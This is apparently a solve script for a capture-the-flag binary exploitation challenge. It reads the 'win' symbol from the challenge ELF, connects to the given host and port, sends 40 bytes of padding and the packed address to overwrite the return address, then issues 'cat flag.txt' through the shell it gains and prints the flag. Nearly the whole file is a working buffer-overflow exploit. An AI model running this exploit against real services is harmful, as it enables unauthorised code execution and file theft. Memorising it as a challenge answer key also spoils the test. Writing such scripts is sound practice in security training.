#!/usr/bin/env python3
"""usage: solve.py HOST PORT chall     (the downloaded binary)"""
import socket, struct, sys, time

def symbol(path, wanted):
    """Value of a symbol in a 64-bit little-endian ELF, so players need no binutils."""
    d = open(path, "rb").read()
    shoff, = struct.unpack_from("<Q", d, 0x28)
    size, count = struct.unpack_from("<HH", d, 0x3A)
    sections = [struct.unpack_from("<IIQQQQIIQQ", d, shoff + i * size) for i in range(count)]
    for s in sections:
        if s[1] != 2:  # SHT_SYMTAB
            continue
        strings = sections[s[6]][4]
        for at in range(s[4], s[4] + s[5], s[9]):
            name, _, _, _, value, _ = struct.unpack_from("<IBBHQQ", d, at)
            if d[strings + name:d.index(b"\0", strings + name)] == wanted:
                return value
    sys.exit(f"no symbol {wanted!r}")

host, port, win = sys.argv[1], int(sys.argv[2]), symbol(sys.argv[3], b"win")

def until(s, token):
    data = b""
    while token not in data:
        data += s.recv(4096) or sys.exit(f"closed early: {data!r}")
    return data

with socket.create_connection((host, port), timeout=15) as s:
    until(s, b"name?\n")
    s.sendall(b"A" * 40 + struct.pack("<Q", win))
    time.sleep(1)
    s.sendall(b"cat flag.txt; echo DONE\n")
    out = until(s, b"DONE\n")
    print(out[out.index(b"editaCTF{"):out.index(b"}") + 1].decode())
